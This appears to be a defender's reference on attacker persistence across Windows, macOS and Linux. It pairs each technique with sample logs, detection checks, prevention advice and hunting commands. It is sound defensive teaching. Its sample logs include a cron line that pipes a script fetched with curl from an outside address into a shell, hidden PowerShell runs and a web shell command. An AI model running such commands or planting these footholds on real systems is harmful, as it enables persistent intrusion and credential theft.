# Staying on a computer

reviewed: 2026-12-23

## registry-run-key-persistence
was: tech-t1547-001
attack: T1547.001
events: reg-run-keys, sysmon-13, evt-4657
links: attack-startup-folder-persistence, attack-scheduled-task-persistence
source: MITRE ATT&CK, Registry Run Keys / Startup Folder | https://attack.mitre.org/techniques/T1547/001/
source: Microsoft, Run and RunOnce keys | https://learn.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys
source: Microsoft, Autoruns | https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns
source: Microsoft, Sysmon | https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon

Windows keeps a short list of programs to start when somebody signs in. The attacker adds theirs to it.

It takes one line and no special rights. The program comes back after every restart, so ending it once does not remove it.

### Steps
who: bad = Attacker's program | running as j.smith | app
who: reg = Registry | the start-up list | db
who: win = Windows | at the next sign-in | laptop

bad > reg: Add me to the list
Each person has their own list, and may write to it without being an administrator.
log: reg | Sysmon log, event 13 | on the laptop
Image = C:\Users\j.smith\AppData\Roaming\upd\upd.exe ! The program that wrote the line.
TargetObject = HKU\S-1-5-21-...-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\OneDrive Update ! A name chosen to look dull.
Details = C:\Users\j.smith\AppData\Roaming\upd\upd.exe ! OneDrive does not live here.

bad > bad: The laptop restarts
Nothing is running now. The line in the registry is waiting.
quiet: This is why ending the program is not enough.

win > bad: Start everything on the list
At the next sign-in Windows starts the attacker's program with the rest.
log: win | Sysmon log, event 1 | on the laptop
Image = C:\Users\j.smith\AppData\Roaming\upd\upd.exe
ParentImage = C:\Windows\explorer.exe ! Programs on this list are started by Explorer, just after sign-in.
User = CORP\j.smith

### Check
- Read the path, not the name. Anything in AppData, Temp, ProgramData or Public needs a second look.
- Check the file's signature, and when it first appeared on that computer.
- Search every other computer for the same value name or file.

### Normal
Chat, music, updater and printer programs all use this list, and plenty of them live in AppData. They are signed, and the same line is on many computers.

### Stop
- Allow only approved programs to run from folders that people can write to.
- Collect these lists from every computer once a week, and look at what is new.

### Find
For one person | HKCU\Software\Microsoft\Windows\CurrentVersion\Run | Windows | registry | Also RunOnce, which clears itself after one use.
For everybody | HKLM\Software\Microsoft\Windows\CurrentVersion\Run | Windows | registry | Needs an administrator to write. Check WOW6432Node too.
All of it in one window | Autoruns, with "Hide Microsoft Entries" ticked | Windows | command | Free from Microsoft. It covers far more places than these.

## startup-folder-persistence
attack: T1547.001
events: sysmon-13, sysmon-1, sysmon-11
links: attack-registry-run-key-persistence
source: MITRE ATT&CK, Registry Run Keys / Startup Folder | https://attack.mitre.org/techniques/T1547/001/
source: Microsoft, Autoruns | https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns
source: Microsoft, Sysmon | https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon

Anything placed in the Startup folder opens when that person signs in. The attacker drops a shortcut or a script there.

It is the simplest way to stay on a Windows computer. It needs no tools at all, only the ability to save a file.

### Steps
who: bad = Attacker's program | has just arrived | app
who: dir = Startup folder | opened at sign-in | bucket
who: user = j.smith | signs in tomorrow | user

bad > dir: Save one file
A shortcut, a script or the program itself will do.
log: dir | Sysmon log, event 11 | on the laptop
Image = C:\Windows\System32\wscript.exe ! A script put it there, not an installer.
TargetFilename = C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\Notes.lnk

user > dir: Sign in the next morning
Explorer opens everything in the folder, one after another.
log: dir | Sysmon log, event 1 | on the laptop
Image = C:\Windows\System32\mshta.exe ! The shortcut was called Notes. This is what it opens.
CommandLine = mshta.exe C:\Users\j.smith\AppData\Local\n.hta
ParentImage = C:\Windows\explorer.exe

bad > bad: Carry on as before
The attacker's program is back, with the same rights as the person.
quiet: What it does next has its own signs. Follow the program from here.

### Check
- Open the folder and read where each shortcut really points.
- Look at who created the file. An installer is normal, and a script or an archive tool is not.
- Check the folder for all users as well as the person's own.

### Normal
Few modern programs use this folder. Expect one or two old office tools, often the same ones on every computer in a department.

### Stop
- Block scripts and programs from running out of the Startup folders, using application control.
- Take away the everyday need for administrator rights, so that at least the shared folder is safe.

### Find
One person's folder | %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup | Windows | path | Type shell:startup in the Run box to open it.
The folder for everyone | %PROGRAMDATA%\Microsoft\Windows\Start Menu\Programs\StartUp | Windows | path | Type shell:common startup. Writing here needs an administrator.

## scheduled-task-persistence
was: tech-t1053-005
attack: T1053.005
tools: schtasks
events: evt-4698, sysmon-1, evt-4699, evt-task-106
links: attack-registry-run-key-persistence, attack-group-policy-abuse
source: MITRE ATT&CK, Scheduled Task | https://attack.mitre.org/techniques/T1053/005/
source: Microsoft, event 4698 | https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4698
source: Microsoft, event 4688 | https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688

Windows can run a program at a set time or whenever something happens. The attacker makes a task that starts theirs.

A task can run as SYSTEM, the most powerful account on the computer, with nobody signed in. There are often over a hundred tasks already, so one more is easy to miss.

### Steps
who: me = Attacker | administrator here | laptop
who: ts = Task Scheduler | keeps the list | log
who: bad = Attacker's program | waits its turn | app

me > ts: Run this every ten minutes
The built-in schtasks command does it in one line.
log: ts | Security log, event 4698 | on the laptop
Account Name = adm.wong
Task Name = \Microsoft\Windows\Maintenance\SystemCheck ! Hidden among Microsoft's own tasks.
Task Content = <Command>powershell.exe</Command> <Arguments>-w hidden -f C:\ProgramData\s.ps1</Arguments> <UserId>S-1-5-18</UserId> ! A hidden script from ProgramData. S-1-5-18 is SYSTEM.
then: Needs Audit Other Object Access Events turned on.

ts > bad: It is time
Windows starts the program, whether or not anyone is signed in.
log: bad | Security log, event 4688 | on the laptop
New Process Name = C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Creator Process Name = C:\Windows\System32\svchost.exe ! Tasks are started by the scheduler service.
Process Command Line = powershell.exe -w hidden -f C:\ProgramData\s.ps1

me > ts: Hide the task
Some attackers delete part of its registry entry, so that the usual tools stop listing it.
quiet: The task still runs. Compare the registry with the list from schtasks to find it.

### Check
- Read the whole Task Content: what runs, as whom, and what triggers it.
- Compare the task's folder with who made it. People do not add tasks under \Microsoft\Windows.
- See whether the same task turned up on other computers at the same time.

### Normal
Software updates, backups and company tools make tasks all the time. They come from an installer or a management server, and point at Program Files.

### Stop
- Turn on the auditing, because without it the making of a task is not in the Security log.
- Keep administrator rights rare. An ordinary user's task can only run with that user's rights.

### Find
Task files | C:\Windows\System32\Tasks | Windows | path | One readable file for each task.
Tasks in the registry | HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree | Windows | registry | An entry with no SD value is being hidden.
The list | schtasks /query /fo LIST /v | Windows | command | Shows what each one runs, and when it last ran.

## wmi-event-subscription-persistence
was: tech-t1546-003
attack: T1546.003
events: sysmon-19, evt-wmi-5861
links: attack-scheduled-task-persistence, attack-living-off-the-land-binaries
source: MITRE ATT&CK, WMI Event Subscription | https://attack.mitre.org/techniques/T1546/003/
source: Microsoft, monitoring WMI events | https://learn.microsoft.com/en-us/windows/win32/wmisdk/monitoring-events
source: Sigma, WMI event subscription | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/wmi_event/sysmon_wmi_event_subscription.yml
source: Microsoft, attack surface reduction rules | https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference

Windows has a management system, WMI, that can watch for something to happen and then act. The attacker sets a rule: when this happens, run my program.

The rule lives in a database, not in a file or the usual start-up places. It runs as SYSTEM, and many clean-up tools never look there.

### Steps
who: me = Attacker | administrator here | laptop
who: wmi = WMI database | holds the rules | db
who: bad = Attacker's program | set off by the rule | app

me > wmi: Watch for this
First comes a filter: for instance, "the computer has been on for five minutes".
log: wmi | Sysmon log, event 19 | on the laptop
Operation = Created
Name = SCM Event Check ! Any name will do, and dull ones are popular.
User = CORP\adm.wong

me > wmi: Then do this
Next comes a consumer: the command to run.
log: wmi | Sysmon log, event 20 | on the laptop
Type = Command Line ! This kind runs a program. "Script" is the other one to fear.
Destination = powershell.exe -w hidden -f C:\Windows\Temp\w.ps1 ! What will be run.

me > wmi: Join the two together
Without this link nothing happens, so this is the moment it goes live.
log: wmi | Sysmon log, event 21 | on the laptop
Consumer = CommandLineEventConsumer.Name="SCM Event Check"
Filter = __EventFilter.Name="SCM Event Check"
then: Without Sysmon, look for event 5861 in the WMI-Activity log, which is on by default.

wmi > bad: It happened, so run
The program starts, and nobody is signed in.
log: bad | Sysmon log, event 1 | on the laptop
ParentImage = C:\Windows\System32\wbem\WmiPrvSE.exe ! WMI started it.
User = NT AUTHORITY\SYSTEM

### Check
- List all three parts. A real rule has a filter, a consumer and a link, and you should know what made it.
- Read the command in the consumer. Encoded text, Temp folders and PowerShell are bad signs.
- Remove the link, the consumer and the filter, then restart and look again.

### Normal
Windows has one called "SCM Event Log Consumer", and some hardware makers add one for their management tools. These are the same on every computer of that model.

### Stop
- Turn on the attack surface reduction rule that blocks persistence through WMI.
- Limit administrator rights, as the rule cannot be made without them.

### Find
Links in place | Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding | Windows | command | Do the same for __EventFilter and __EventConsumer.
Rules being made | Microsoft-Windows-WMI-Activity/Operational, event 5861 | Windows | log | On by default, so it may already hold the answer.
The database | C:\Windows\System32\wbem\Repository\OBJECTS.DATA | Windows | path | Can be searched for the consumer's name in an investigation.

## windows-service-execution
was: tech-t1543-003, tech-t1569-002
attack: T1569.002, T1543.003
tools: *PsExec, sc.exe, Impacket psexec
events: evt-7045, evt-4697, reg-services
links: attack-smb-and-admin-share-lateral-movement, service-smb, service-rpc-dcom-endpoint-mapper
source: MITRE ATT&CK, Service Execution | https://attack.mitre.org/techniques/T1569/002/
source: Microsoft, PsExec | https://learn.microsoft.com/en-us/sysinternals/downloads/psexec
source: Microsoft, sc create | https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-create
source: Microsoft, event 4697 | https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4697

A service is a program Windows runs in the background, usually as SYSTEM. The attacker installs one, often on a computer across the network, and it does what they say.

It is a remote control that Windows provides. With one administrator login, a command can be run on any number of computers.

### Steps
who: me = Attacker | has an admin login | laptop
who: srv = Server | accepts remote admin | server
who: svc = New service | runs as SYSTEM | app

me > srv: Copy a program across
It goes to the hidden share that administrators can use, ADMIN$.
log: srv | Security log, event 5145
Account Name = adm.wong
Share Name = \\*\ADMIN$
Relative Target Name = kQzVpXaT.exe ! Random letters. PsExec itself uses PSEXESVC.exe.
Source Address = 10.0.4.23

me > svc: Make it a service, and start it
The Windows service manager takes the order over the network.
log: srv | System log, event 7045
Service Name = BtOB ! Four random letters is what Impacket's psexec makes up.
Service File Name = %systemroot%\kQzVpXaT.exe
Service Account = LocalSystem ! Full control of the computer.
Service Start Type = demand start
then: This one is on by default. Event 4697 says the same in the Security log, if you turn it on.

svc > me: Here is your command prompt
Whatever is typed runs on the server.
log: srv | Security log, event 4688
New Process Name = C:\Windows\System32\cmd.exe
Creator Process Name = C:\Windows\kQzVpXaT.exe ! Services do not normally open a command prompt.

me > srv: Remove the service
The service and the file are deleted when the attacker is done.
quiet: Removing a service is not logged by default. The 7045 stays behind.

### Check
- Look at the service's name and path. Random letters, or a file straight under C:\Windows, is a tool.
- Find the network login (event 4624, type 3) in the same second. It gives you the account and address.
- Search all servers for the same service name. It is rarely used once.

### Normal
Your own administrators may use PsExec, and management tools install services every day. Agree who does it and from where, so that the rest stands out.

### Stop
- Block file sharing between workstations. Servers should take it only from management computers.
- Turn on the attack surface reduction rule that blocks programs started by PsExec and WMI.
- Use a different administrator account for each tier, so that one login cannot reach everything.

### Find
Services installed | System log, event 7045 | Windows | log | On by default, on every Windows computer.
Services in place | HKLM\SYSTEM\CurrentControlSet\Services | Windows | registry | ImagePath is what will be run.

## dll-search-order-hijacking-and-side-loading
was: tech-t1574
attack: T1574.001
events: sysmon-7, sysmon-1
links: attack-living-off-the-land-binaries, attack-process-injection
source: MITRE ATT&CK, DLL | https://attack.mitre.org/techniques/T1574/001/
source: Microsoft, how Windows looks for a DLL | https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order
source: Microsoft, Sysmon | https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon

Programs are built from smaller files called DLLs, and Windows looks for them in a set order, starting with the program's own folder. The attacker puts a false one where it will be found first.

The program that starts is genuine and signed, so everything looks right. The attacker's code runs inside it.

### Steps
who: me = Attacker | can save files | laptop
who: exe = Trusted program | signed by its maker | shield
who: c2 = Attacker's server | waits for a call | server

me > me: Bring a trusted program
A real, signed program is copied to a folder of the attacker's choice, with a false DLL beside it.
log: me | Sysmon log, event 11 | on the computer under attack
Image = C:\Windows\explorer.exe
TargetFilename = C:\ProgramData\Vendor\version.dll ! version.dll belongs to Windows, in System32.

me > exe: Start it
The program needs version.dll, and looks in its own folder before anywhere else.
log: exe | Sysmon log, event 7 | on the laptop
Image = C:\ProgramData\Vendor\Updater.exe ! A genuine program, in the wrong place.
ImageLoaded = C:\ProgramData\Vendor\version.dll
Signed = false ! A trusted program is loading a file nobody signed.

exe > c2: Call out
To the firewall and the antivirus, a well-known program is using the internet.
log: exe | Sysmon log, event 3 | on the laptop
Image = C:\ProgramData\Vendor\Updater.exe
DestinationIp = 198.51.100.44
DestinationPort = 443

### Check
- Ask where that program should live. A signed program in ProgramData, Temp or a user's folder is the clue.
- List the DLLs beside it, and check which are signed and by whom.
- Search all computers for the same DLL's hash.

### Normal
A lot of ordinary software ships DLLs with no signature. Those sit in Program Files, came with an installer, and have been there for months.

### Stop
- Use application control for DLLs as well as programs. It is more work, and it is what stops this.
- Do not let ordinary users write to folders that programs run from.
- If you write software, load DLLs by their full path.

### Find
DLLs as they load | Sysmon log, event 7 | Windows | log | Very busy. Limit it to unsigned files in folders people can write to.
Libraries Windows always finds first | HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs | Windows | registry | These cannot be swapped this way.

## launchagent-and-launchdaemon-persistence
attack: T1543.001, T1543.004
links: artefact-macos-keychain, attack-cron-and-systemd-timer-persistence
source: Apple, managing login items and background tasks | https://support.apple.com/guide/deployment/manage-login-items-background-tasks-mac-depdca572563/web
source: Apple, scripts and launchd | https://support.apple.com/guide/terminal/script-management-with-launchd-apdc6c1077b-5d5d-4d35-9c19-60f2397b2369/mac
source: Apple, the background item event | https://developer.apple.com/documentation/endpointsecurity/es_event_btm_launch_item_add_t
source: MITRE ATT&CK, Launch Agent | https://attack.mitre.org/techniques/T1543/001/
source: MITRE ATT&CK, Launch Daemon | https://attack.mitre.org/techniques/T1543/004/

A Mac starts its background programs from small settings files. The attacker adds a file that starts theirs, either when one person signs in (an agent) or when the Mac turns on (a daemon).

An agent needs no password at all to add. A daemon needs an administrator once, and from then on runs as root.

### Steps
who: bad = Attacker's program | the user opened it | app
who: ld = launchd | starts everything | laptop
who: you = Mac's owner | may see a notice | user

bad > ld: Save a settings file
It is a short text file that names a program and says "run at load".
log: ld | Endpoint Security, BTM_LAUNCH_ITEM_ADD | on the Mac
item_type = agent
item_url = file:///Users/jo/Library/LaunchAgents/com.apple.softwareupdate.plist ! Apple's own files are never in a user's folder.
executable_path = /Users/jo/Library/.cache/update ! A hidden folder.
instigator = /bin/bash ! A script added it, not an installer.
then: Watch these live on a Mac with "sudo eslogger btm_launch_item_add".

ld > you: "Background Items Added"
Since macOS 13 the Mac shows a short notice, which is easily waved away.
quiet: The notice is not a log, though the item stays listed in System Settings under Login Items.

ld > bad: Start it, and keep it going
If it stops, launchd can start it again.
quiet: Running a known item makes no special record. An endpoint tool sees a program whose parent is launchd.

### Check
- Read each file and ask what program it starts, and whether that program is signed.
- Be suspicious of a name beginning com.apple outside /System/Library.
- Look at what was downloaded and opened in the minutes before the file appeared.

### Normal
Chat apps, cloud storage, printers and security tools all add these. Theirs point into /Applications or /Library, and are signed by the maker.

### Stop
- Manage login items from your device management, so that only known ones may run.
- Do not give people administrator accounts for daily work, which keeps daemons out of reach.

### Find
For one person | ~/Library/LaunchAgents | macOS | path | The most common hiding place, as no password is needed.
For everyone | /Library/LaunchAgents and /Library/LaunchDaemons | macOS | path | Daemons run as root.
Everything the Mac knows about | sudo sfltool dumpbtm | macOS | command | Lists each background item with its maker and whether it is allowed.

## cron-and-systemd-timer-persistence
attack: T1053.003, T1053.006
events: ref-linux-auditd-and-linux-auditing, ref-linux-journalctl-and-linux-logging
links: attack-ssh-authorized-keys-persistence, artefact-shell-history, service-ssh
source: Linux manual, crontab | https://man7.org/linux/man-pages/man5/crontab.5.html
source: Linux manual, systemd timers | https://man7.org/linux/man-pages/man5/systemd.timer.5.html
source: Linux audit, what each field means | https://github.com/linux-audit/audit-documentation/blob/main/specs/fields/field-dictionary.csv
source: MITRE ATT&CK, Cron | https://attack.mitre.org/techniques/T1053/003/
source: MITRE ATT&CK, Systemd Timers | https://attack.mitre.org/techniques/T1053/006/

Linux has two ways to run something on a timetable: cron, which is old and simple, and systemd timers. The attacker adds a line or a small file to either.

Every minute, if they like, the server fetches and runs whatever the attacker wants. Kill the program and it is back before you have finished typing.

### Steps
who: me = Attacker | has a shell | laptop
who: srv = Linux server | keeps the timetable | server
who: c2 = Attacker's server | holds the script | cloud

me > srv: Add a line to the timetable
A new file in /etc/cron.d is read at once. Nothing has to be restarted.
log: srv | Audit log, a watched file
exe = /usr/bin/bash
name = /etc/cron.d/php-sessions ! Named to look like part of the web server.
nametype = CREATE
auid = 1001 ! The person who signed in, even if they became root later.
key = cron ! The label you gave the rule.
then: It appears only if you asked for it, with a rule such as "-a always,exit -F arch=b64 -F dir=/etc/cron.d -F perm=wa -F key=cron".

srv > c2: Fetch and run
The line says: every five minutes, download a script and run it.
log: srv | systemd journal
SYSLOG_IDENTIFIER = CRON
MESSAGE = (root) CMD (curl -fsSL http://203.0.113.52/s | sh) ! Downloading a script straight into a shell.
then: The same line, every five minutes, for as long as it lasts.

me > srv: Clear up
The attacker deletes their files. The timetable brings them back.
quiet: Look for the thing that puts it back, not only for the thing itself.

### Check
- Read every timetable: the system's, each user's, and the systemd timers.
- Look for curl or wget joined to a shell, for encoded text, and for programs in /tmp or /dev/shm.
- Ask the package manager who owns each file in /etc/cron.d. A file with no owner was added by hand.

### Normal
Servers run dozens of these: log rotation, certificate renewal, backups. They came with a package or your own setup tool, and call programs in /usr.

### Stop
- List who may use cron in /etc/cron.allow. Everyone else is then refused.
- Watch the timetable folders with audit rules or a file checker.
- Stop servers from reaching addresses they have no need for, and the download fails.

### Find
System timetables | /etc/crontab and /etc/cron.d/ | Linux | path | Also cron.hourly, cron.daily and the rest.
Each person's timetable | /var/spool/cron/ | Linux | path | On Debian and Ubuntu, in the crontabs folder inside it.
Timers | systemctl list-timers --all | Linux | command | Then "systemctl cat" the service it starts.

## ssh-authorized-keys-persistence
attack: T1098.004
events: ref-linux-auditd-and-linux-auditing, ref-linux-journalctl-and-linux-logging
links: service-ssh, artefact-ssh-private-keys, attack-ssh-abuse
source: OpenBSD manual, sshd | https://man.openbsd.org/sshd
source: OpenBSD manual, sshd_config | https://man.openbsd.org/sshd_config
source: Linux manual, journal fields | https://man7.org/linux/man-pages/man7/systemd.journal-fields.7.html
source: MITRE ATT&CK, SSH Authorized Keys | https://attack.mitre.org/techniques/T1098/004/

SSH lets you sign in with a key pair instead of a password. The server keeps a list of the keys it accepts, and the attacker adds theirs.

They can come back whenever they like, as that user. Changing the password makes no difference, because the password is not used.

### Steps
who: me = Attacker | has a shell for now | laptop
who: srv = Linux server | lists trusted keys | server

me > srv: Add one line to a file
Each user has a file of trusted keys, and may write to their own.
log: srv | Audit log, a watched file
exe = /usr/bin/bash ! A shell. Your setup tool would show its own name.
name = /home/deploy/.ssh/authorized_keys
auid = 33 ! The web server's own account, which should never touch this file.
key = sshkeys
then: Only if you have an audit rule on the file. Most servers do not.

me > srv: Leave, and come back next week
The key fits, so there is no password to guess.
log: srv | systemd journal
SYSLOG_IDENTIFIER = sshd ! On the newest OpenSSH versions it may say sshd-session.
MESSAGE = Accepted publickey for deploy from 203.0.113.9 port 52144 ssh2: ED25519 SHA256:q7Zt...x0E ! The last part is the key's fingerprint. Compare it with the ones you know.

### Check
- Match the fingerprint in the log to a key and a person. An unknown fingerprint is the answer.
- Look at when each authorized_keys file was last changed, on every server.
- Look beyond that file. sshd_config can name other places to read keys from.

### Normal
Teams add keys when people join, and setup tools rewrite the file. Those changes happen on many servers together, and through the same tool.

### Stop
- Keep the key lists in one place, owned by root, and let your setup tool overwrite any changes.
- Better, use short-lived SSH certificates, so there are no lists to edit.
- Turn off SSH sign-in for root and for accounts that run services.

### Find
Trusted keys | ~/.ssh/authorized_keys | Linux | path | For every user, including root and the service accounts.
Fingerprints of those keys | ssh-keygen -lf ~/.ssh/authorized_keys | Linux | command | Prints them the way the log shows them.
Sign-ins | journalctl -t sshd --since "7 days ago" | Linux | command | Look for "Accepted publickey".

## pam-backdoors-and-credential-interception
attack: T1556.003
events: ref-linux-auditd-and-linux-auditing, ref-linux-journalctl-and-linux-logging
links: service-ssh, artefact-etc-shadow, attack-ssh-authorized-keys-persistence
source: Linux manual, PAM settings | https://man7.org/linux/man-pages/man5/pam.d.5.html
source: Linux manual, pam_exec | https://man7.org/linux/man-pages/man8/pam_exec.8.html
source: Debian manual, dpkg verify | https://man7.org/linux/man-pages/man1/dpkg.1.html
source: MITRE ATT&CK, Pluggable Authentication Modules | https://attack.mitre.org/techniques/T1556/003/

On Linux, a set of small files called PAM checks every password. The attacker changes one so that it also accepts a secret password, or writes down everybody's.

It catches real passwords as people sign in, for SSH, sudo and anything else that uses PAM. Those passwords often work on other servers too.

### Steps
who: me = Attacker | is already root | laptop
who: pam = PAM | checks passwords | lock
who: you = Administrator | signs in as normal | user

me > pam: Swap the part that checks passwords
The replacement behaves the same, with one extra password that always works.
log: pam | Audit log, a watched file | on the server
exe = /usr/bin/cp ! A package update would show dpkg or rpm.
name = /usr/lib/x86_64-linux-gnu/security/pam_unix.so ! The module that checks passwords.
auid = 1001
key = pam

you > pam: Sign in
The sign-in works. A copy of the password goes to a hidden file.
quiet: The sign-in is logged as it always is. Nothing says the password was copied.

me > pam: Use the secret password
Any username works with it, root included.
log: pam | systemd journal | on the server
SYSLOG_IDENTIFIER = sshd
MESSAGE = Accepted password for root from 203.0.113.9 port 40022 ssh2 ! Root, by password, from outside.
then: Some versions of this attack leave out the line altogether. Then the network connection is all you have.

### Check
- Ask the package manager to verify its files. A changed pam_unix.so will not match.
- Read the files in /etc/pam.d for any line you did not put there, above all pam_exec.
- Assume every password typed on that server since the change is known.

### Normal
System updates replace these files, and joining a directory service adds lines. The package log has an entry at the same time.

### Stop
- Use SSH keys or certificates rather than passwords, so there is nothing to catch.
- Check these files daily against a known good copy, from another computer.
- Rebuild the server once this is found. You cannot trust its own tools any more.

### Find
PAM's settings | /etc/pam.d/ | Linux | path | One file for each service: sshd, sudo, login.
The modules | /lib/x86_64-linux-gnu/security/ | Linux | path | On Red Hat, /usr/lib64/security/.
Files that were changed | dpkg --verify libpam-modules | Linux | command | On Red Hat, "rpm -V pam". No output means no change.

## web-shell
attack: T1505.003
events: evt-4688, sysmon-1, evt-app-1000
links: service-http, attack-os-command-injection, attack-file-inclusion
source: Microsoft, web shell attacks | https://www.microsoft.com/en-us/security/blog/2021/02/11/web-shell-attacks-continue-to-rise/
source: MITRE ATT&CK, Web Shell | https://attack.mitre.org/techniques/T1505/003/
source: Microsoft, the web server's log fields | https://learn.microsoft.com/en-us/windows/win32/http/w3c-logging

A small page is left on a website that runs whatever command it is sent. The attacker opens it in a browser and controls the server from there.

It uses the same port and address as the website itself, so the firewall has no objection. Fixing the hole they came through does not remove it.

### Steps
who: me = Attacker | needs only a browser | laptop
who: web = Web server | runs the website | globe
who: os = The server itself | behind the site | server

me > web: Upload a page
A flaw, or an upload form that accepts anything, lets them save a file where pages are kept.
log: web | Sysmon log, event 11
Image = C:\Windows\System32\inetsrv\w3wp.exe ! The web server wrote a page. It should only read them.
TargetFilename = C:\inetpub\wwwroot\images\banner.aspx ! A page, in a folder for pictures.

me > web: Open it, with a command
Each visit carries one command, and the answer comes back as a web page.
log: web | IIS access log
c-ip = 203.0.113.64
cs-method = POST
cs-uri-stem = /images/banner.aspx ! No other visitor has ever asked for this address.
sc-status = 200
then: Look for a page with one visitor, no links to it, and only POST requests.

web > os: Run it
The website starts a command prompt, which websites do not do.
log: os | Security log, event 4688
New Process Name = C:\Windows\System32\cmd.exe
Creator Process Name = C:\Windows\System32\inetsrv\w3wp.exe ! The clearest sign there is.
Process Command Line = cmd.exe /c whoami /all

### Check
- Look for a shell or script tool started by the web server: w3wp.exe, nginx, httpd, php-fpm or java.
- Compare the website's files with your last release. Anything extra needs explaining.
- Before you delete it, read the access log for that page. It lists the addresses and times.

### Normal
A few old applications really do run commands, for example to resize pictures. It is always the same command, from the same page.

### Stop
- Do not let the web server's account write to folders it runs pages from.
- Store uploads somewhere that never runs code, and check what kind of file each one is.
- Patch anything that faces the internet within days, as most of these follow a public flaw.

### Find
Website files, newest first | Get-ChildItem C:\inetpub\wwwroot -Recurse | Sort-Object LastWriteTime -Descending | Windows | command | Dates can be faked, so compare with a clean copy too.
Visits | C:\inetpub\logs\LogFiles | Windows | path | On Linux, look in /var/log/nginx or /var/log/apache2.
Website files | /var/www | Linux | path | Search for exec, system, eval and base64_decode.

## bootkit
attack: T1542.003
tools: BlackLotus
events: sysmon-3, sysmon-13, def-5001, sysmon-6, evt-3077, evt-4826, evt-5038
links: attack-evil-maid, attack-log-clearing-and-defence-impairment
source: Microsoft, investigating BlackLotus | https://www.microsoft.com/en-us/security/blog/2023/04/11/guidance-for-investigating-attacks-using-cve-2022-21894-the-blacklotus-campaign/
source: Microsoft, how Windows protects its start-up | https://learn.microsoft.com/en-us/windows/security/operating-system-security/system-security/secure-the-windows-10-boot-process
source: MITRE ATT&CK, Bootkit | https://attack.mitre.org/techniques/T1542/003/

A program that starts before Windows does. It is loaded by the computer's own start-up code, so it is in place before the antivirus wakes up.

It can switch off the protections that would find it. Reinstalling Windows may not remove it, because it lives in a separate part of the disk.

### Steps
who: me = Attacker | already administrator | laptop
who: esp = Boot partition | read before Windows | lock
who: win = Windows | starts afterwards | server

me > esp: Change the start-up files
A small hidden part of the disk holds the first programs the computer runs. BlackLotus put its own there.
quiet: Windows does not record changes to this partition. An endpoint tool may see it being opened.

me > win: Switch off a protection
A setting that keeps bad drivers out is turned off, ready for the restart.
log: win | Sysmon log, event 13 | on the server
TargetObject = HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity\Enabled
Details = DWORD (0x00000000) ! Off. Nobody turns this off by hand without a reason.

esp > win: Load first, then start Windows
By the time Windows is ready, its security has already been tampered with.
log: win | System log, event 7023 | on the server
then: It says that the Microsoft Defender Antivirus Service stopped with an error. That, just after a restart, is worth a call.

win > me: Report in
BlackLotus made its calls from inside a Windows program.
log: win | Sysmon log, event 3 | on the server
Image = C:\Windows\System32\winlogon.exe ! The sign-in screen has no reason to use the internet.
DestinationPort = 80

### Check
- Mount the boot partition and look at the dates. Files newer than the rest, or that refuse to be read, are suspect.
- See whether Defender or another protection stopped working after a restart, for no known reason.
- Take the computer off the network, and rebuild it with the boot partition wiped as well.

### Normal
Windows updates do change the boot files, a few times a year, on every computer in the same week.

### Stop
- Keep Secure Boot on, and install the updates that block old, unsafe boot files.
- Update the computer's own firmware, not only Windows.
- Keep administrator rights rare, as this cannot be installed without them.

### Find
The boot partition | mountvol S: /S | Windows | command | Then look in S:\EFI\Microsoft\Boot. Unmount it with "mountvol S: /D".
Is Secure Boot on? | Confirm-SecureBootUEFI | Windows | command | Needs an administrator. It should say True.
